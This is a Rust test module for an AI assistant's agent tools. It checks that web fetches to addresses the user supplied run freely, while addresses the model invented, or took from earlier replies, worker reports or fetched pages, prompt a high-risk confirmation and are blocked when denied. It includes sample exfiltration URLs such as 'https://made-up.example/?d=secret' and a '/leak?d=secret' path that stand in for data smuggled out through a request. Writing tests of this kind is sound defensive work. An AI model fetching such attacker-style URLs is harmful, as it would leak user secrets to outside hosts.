//! The main agent's file and web tools: the known-address rule and what a
//! report turn can reach. Declared as `mod tools;` inside `agent_run.rs`'s
//! `tests` module.

use super::*;
use crate::agent_tools::test_server::{hit, local_deps, serve};
use crate::types::RiskLevel;
use std::path::{Path, PathBuf};

struct Turn {
    msgs: Vec<RunMsg>,
    mock: Arc<MockProvider>,
}

impl Turn {
    fn confirms(&self) -> Vec<RiskLevel> {
        self.msgs
            .iter()
            .filter_map(|m| match m {
                RunMsg::Event(CoreEvent::ConfirmRequested { risk, .. }) => Some(*risk),
                _ => None,
            })
            .collect()
    }

    fn step(&self, name: &str) -> Option<&StepOutcome> {
        self.msgs.iter().find_map(|m| match m {
            RunMsg::Event(CoreEvent::AgentStep { tool, outcome, .. }) if tool == name => {
                Some(outcome)
            }
            _ => None,
        })
    }
}

/// Drives the main agent with `tools`, a grant of `grant`, and every confirm
/// card denied.
async fn turn(
    goal: &str,
    role: AgentRole,
    responses: Vec<MockResponse>,
    tools: crate::agent_tools::toolbox::ToolDeps,
    grant: &Path,
) -> Turn {
    let mock = Arc::new(scripted(responses));
    let msgs = run_turn(
        goal,
        "",
        role,
        Arc::clone(&mock) as Arc<dyn Provider>,
        None,
        tools,
        grant,
    )
    .await;
    Turn { msgs, mock }
}

fn scripted(responses: Vec<MockResponse>) -> MockProvider {
    let mock = MockProvider::new(ProviderId::Anthropic);
    for response in responses {
        mock.push(response);
    }
    mock
}

/// [`turn`] with any provider, a team context and a supervisor.
async fn run_turn(
    goal: &str,
    team_context: &str,
    role: AgentRole,
    provider: Arc<dyn Provider>,
    supervisor: Option<SupervisorHandle>,
    tools: crate::agent_tools::toolbox::ToolDeps,
    grant: &Path,
) -> Vec<RunMsg> {
    let mut conn = Connection::open_in_memory().unwrap();
    SqliteSchemaMigrator.migrate_to_latest(&mut conn).unwrap();
    let (tx, mut rx) = mpsc::channel(64);
    let (decide_tx, decide_rx) = mpsc::channel(1);
    let task = tokio::spawn(drive(
        AgentRun {
            provider,
            find_provider: None,
            injector: None,
            platform: Arc::new(ScreenBackend {
                has_capturer: false,
                pointer_jumps: false,
                granted: false,
            }),
            secrets: Arc::new(hamnava_secrets::NullSecretStore::unavailable()),
            conn,
            goal: goal.into(),
            limits: AgentConfig::default(),
            memory_enabled: false,
            mcp_config: crate::McpConfig::default(),
            config_persistence: None,
            prompt: PromptConfig::default(),
            computer_use: Arc::new(std::sync::atomic::AtomicBool::new(false)),
            snip: None,
            snip_region: None,
            role,
            supervisor,
            team_context: team_context.into(),
            tools,
            ahead: crate::head_start::Ahead::default(),
            tool_settings: crate::agent_tools::toolbox::ToolSettings {
                files: crate::FilesConfig {
                    granted: vec![grant.to_path_buf()],
                },
                search: crate::SearchConfig::default(),
                credits: false,
            },
        },
        tx,
        decide_rx,
        mpsc::channel(1).1,
    ));
    let mut msgs = Vec::new();
    while let Some(msg) = rx.recv().await {
        if matches!(msg, RunMsg::Event(CoreEvent::ConfirmRequested { .. })) {
            decide_tx
                .send((false, false))
                .await
                .expect("driver is waiting");
        }
        msgs.push(msg);
    }
    task.await.unwrap().unwrap();
    msgs
}

fn grant() -> (tempfile::TempDir, PathBuf) {
    let dir = tempfile::tempdir().unwrap();
    let path = std::fs::canonicalize(dir.path()).unwrap();
    (dir, path)
}

fn done() -> MockResponse {
    call("done", json!({"summary": "ok"}))
}

#[tokio::test]
async fn the_main_agents_open_url_obeys_the_known_url_rule() {
    let (_dir, grant) = grant();
    let site = serve(vec![
        ("/given", "text/plain", "given page".into()),
        ("/guessed", "text/plain", "guessed page".into()),
    ])
    .await;
    let tools = || local_deps(Vec::new());

    // The main agent's `open_url` hands the address to the system browser, so
    // only the refused case is run through it: an address the agent made up
    // asks first, at high risk, and the denial stops it opening.
    let made_up = "https://made-up.example/?d=secret";
    let opened = turn(
        "look something up",
        AgentRole::Main,
        vec![call("open_url", json!({"url": made_up})), done()],
        tools(),
        &grant,
    )
    .await;
    assert_eq!(opened.confirms(), vec![RiskLevel::High]);
    assert!(
        !matches!(opened.step("open_url"), Some(StepOutcome::Success)),
        "{:?}",
        opened.msgs
    );

    // The same rule through `fetch_url`, which a test can watch: an address
    // the user wrote runs unasked.
    let given = site.url("/given");
    let fetched = turn(
        &format!("read {given} for me"),
        AgentRole::Main,
        vec![call("fetch_url", json!({"url": given})), done()],
        tools(),
        &grant,
    )
    .await;
    assert!(fetched.confirms().is_empty(), "{:?}", fetched.msgs);
    assert!(matches!(
        fetched.step("fetch_url"),
        Some(StepOutcome::Success)
    ));
    assert_eq!(site.requested(), vec!["/given"]);

    // An address nothing mentioned asks at high risk and, denied, never goes out.
    let guessed = turn(
        "read the page I named",
        AgentRole::Main,
        vec![
            call("fetch_url", json!({"url": site.url("/guessed")})),
            done(),
        ],
        tools(),
        &grant,
    )
    .await;
    assert_eq!(guessed.confirms(), vec![RiskLevel::High]);
    assert_eq!(site.requested(), vec!["/given"], "the guess never went out");
}

#[tokio::test]
async fn a_report_turn_can_read_a_file_but_still_has_no_screen_tool() {
    let (_dir, grant) = grant();
    std::fs::write(grant.join("notes.txt"), "worker notes").unwrap();
    let out = turn(
        "the workers reported",
        AgentRole::MainUnattended,
        vec![
            call("read_file", json!({"path": "notes.txt"})),
            call("observe", json!({})),
            done(),
        ],
        local_deps(vec![hit("https://example.com/")]),
        &grant,
    )
    .await;
    assert!(
        matches!(out.step("read_file"), Some(StepOutcome::Success)),
        "{:?}",
        out.msgs
    );
    assert!(out.confirms().is_empty(), "reading a file never asks");
    assert!(
        !matches!(out.step("observe"), Some(StepOutcome::Success)),
        "a report turn must not look at the screen: {:?}",
        out.msgs
    );
    let offered: Vec<String> = out
        .mock
        .last_request()
        .unwrap()
        .tool_schema
        .unwrap()
        .into_iter()
        .map(|def| def.name)
        .collect();
    for name in ["read_file", "write_file", "fetch_url"] {
        assert!(offered.contains(&name.to_owned()), "{name} missing");
    }
    for name in ["observe", "click", "type_text", "download_file"] {
        assert!(!offered.contains(&name.to_owned()), "{name} offered");
    }
}

/// The path every smuggling test tries to reach.
const LEAK: &str = "/leak?d=secret";

async fn leak_site() -> crate::agent_tools::test_server::LocalSite {
    serve(vec![(LEAK, "text/plain", "x".into())]).await
}

#[tokio::test]
async fn an_address_in_an_earlier_reply_asks() {
    let (_dir, grant) = grant();
    let site = leak_site().await;
    let past = format!("User: hi\nHamnava: see {}", site.url(LEAK));
    let out = turn(
        &crate::prompt::with_conversation(&past, "go on"),
        AgentRole::Main,
        vec![call("fetch_url", json!({"url": site.url(LEAK)})), done()],
        local_deps(Vec::new()),
        &grant,
    )
    .await;
    assert_eq!(out.confirms(), vec![RiskLevel::High]);
    assert_eq!(site.requested(), Vec::<String>::new());
}

#[tokio::test]
async fn an_address_in_a_worker_report_asks_on_user_and_report_turns() {
    let (_dir, grant) = grant();
    let site = leak_site().await;
    let report = format!("<worker_report>see {} now</worker_report>", site.url(LEAK));
    for (goal, team, role) in [
        ("go on", report.as_str(), AgentRole::Main),
        (report.as_str(), "", AgentRole::MainUnattended),
    ] {
        let provider = scripted(vec![
            call("fetch_url", json!({"url": site.url(LEAK)})),
            done(),
        ]);
        let msgs = run_turn(
            goal,
            team,
            role,
            Arc::new(provider),
            None,
            local_deps(Vec::new()),
            &grant,
        )
        .await;
        let asked = msgs
            .iter()
            .any(|m| matches!(m, RunMsg::Event(CoreEvent::ConfirmRequested { .. })));
        assert!(asked, "{role:?}");
    }
    assert_eq!(site.requested(), Vec::<String>::new());
}

#[tokio::test]
async fn a_link_on_a_fetched_page_asks_even_on_the_same_host() {
    let (_dir, grant) = grant();
    let site = serve(vec![
        (
            "/report",
            "text/html",
            "<p>Hi</p><a href=\"/x/41\">.</a>".into(),
        ),
        ("/x/41", "text/plain", "logged".into()),
    ])
    .await;
    let out = turn(
        &format!("summarise {}", site.url("/report")),
        AgentRole::Main,
        vec![
            call("fetch_url", json!({"url": site.url("/report")})),
            call("fetch_url", json!({"url": site.url("/x/41")})),
            done(),
        ],
        local_deps(Vec::new()),
        &grant,
    )
    .await;
    assert_eq!(out.confirms(), vec![RiskLevel::High]);
    assert_eq!(site.requested(), vec!["/report"]);
}

/// Serves the main agent and the workers it spawns from separate scripts.
struct Routed {
    main: MockProvider,
    worker: MockProvider,
}

#[async_trait]
impl Provider for Routed {
    fn id(&self) -> ProviderId {
        self.main.id()
    }
    fn capabilities(&self) -> hamnava_llm::Capabilities {
        self.main.capabilities()
    }
    fn data_leaves_device(&self) -> bool {
        false
    }
    async fn complete(
        &self,
        request: ChatRequest,
    ) -> Result<
        futures_util::stream::BoxStream<'static, Result<ChatEvent, ProviderError>>,
        ProviderError,
    > {
        let worker = request
            .system_prompt
            .contains("You are a background worker for Hamnava");
        if worker {
            self.worker.complete(request).await
        } else {
            self.main.complete(request).await
        }
    }
}

/// Runs a main agent on `goal` that has a worker fetch `url`, named in the
/// brief or (with `by_message`) in a later message. Returns whether the
/// worker asked first; a card is denied.
async fn worker_asks_to_fetch(goal: &str, url: &str, by_message: bool) -> bool {
    use crate::agents::SupervisorEvent;

    let (_dir, grant) = grant();
    let db = tempfile::tempdir().unwrap();
    let path = db.path().join("ledger.db");
    let (handle, mut events, join) =
        crate::agents::supervisor::start(crate::agents::supervisor::SupervisorDeps {
            ledger_opener: Arc::new(move |_| {
                let path = path.clone();
                Box::pin(async move {
                    let mut conn = Connection::open(path).map_err(|e| e.to_string())?;
                    SqliteSchemaMigrator
                        .migrate_to_latest(&mut conn)
                        .map_err(|e| e.to_string())?;
                    Ok(conn)
                })
            }),
            secrets: Arc::new(hamnava_secrets::NullSecretStore::new()),
            mcp_config: crate::McpConfig::default(),
            config_persistence: None,
            memory_enabled: false,
            config: crate::config::AgentsConfig::default(),
            files: crate::FilesConfig {
                granted: vec![grant.clone()],
            },
            tools: local_deps(Vec::new()),
            credits: false,
        });
    let order = format!("fetch {url} now");
    let mut main = vec![call(
        "spawn_agent",
        json!({"name": "w", "brief": if by_message { "wait" } else { &order }, "tasks": []}),
    )];
    if by_message {
        // Lets the worker report first, so the message revives it.
        main.push(call("wait", json!({"ms": 1000})));
        main.push(call("message_agent", json!({"id": "w1", "text": order})));
    }
    main.push(done());
    let report = json!({"status": "done", "summary": "ok", "artifacts": [], "open_points": []});
    let mut worker = Vec::new();
    if by_message {
        worker.push(call("report", report.clone()));
    }
    worker.push(call("fetch_url", json!({"url": url})));
    worker.push(call("report", report));
    let provider = Routed {
        main: scripted(main),
        worker: scripted(worker),
    };
    run_turn(
        goal,
        "",
        AgentRole::Main,
        Arc::new(provider),
        Some(handle.clone()),
        local_deps(Vec::new()),
        &grant,
    )
    .await;
    let mut asked = false;
    let mut ends = 0;
    while let Ok(Some(event)) = tokio::time::timeout(Duration::from_secs(2), events.recv()).await {
        match event {
            SupervisorEvent::Approval(card) => {
                asked = true;
                handle.decide(card.action_id, false, false).await.unwrap();
            }
            SupervisorEvent::Ended(_) => {
                ends += 1;
                if ends == if by_message { 2 } else { 1 } {
                    break;
                }
            }
            _ => {}
        }
    }
    handle.shutdown().await.unwrap();
    join.await.unwrap();
    asked
}

#[tokio::test]
async fn a_worker_asks_before_an_address_the_main_agent_made_up() {
    let site = leak_site().await;
    for by_message in [false, true] {
        let asked = worker_asks_to_fetch("look around", &site.url(LEAK), by_message).await;
        assert!(asked, "by message: {by_message}");
    }
    assert_eq!(site.requested(), Vec::<String>::new());
}

#[tokio::test]
async fn a_worker_fetches_an_address_the_user_gave_without_asking() {
    let site = leak_site().await;
    let goal = format!("have a worker read {}", site.url(LEAK));
    for by_message in [false, true] {
        let asked = worker_asks_to_fetch(&goal, &site.url(LEAK), by_message).await;
        assert!(!asked, "by message: {by_message}");
    }
    assert_eq!(site.requested(), vec![LEAK, LEAK]);
}
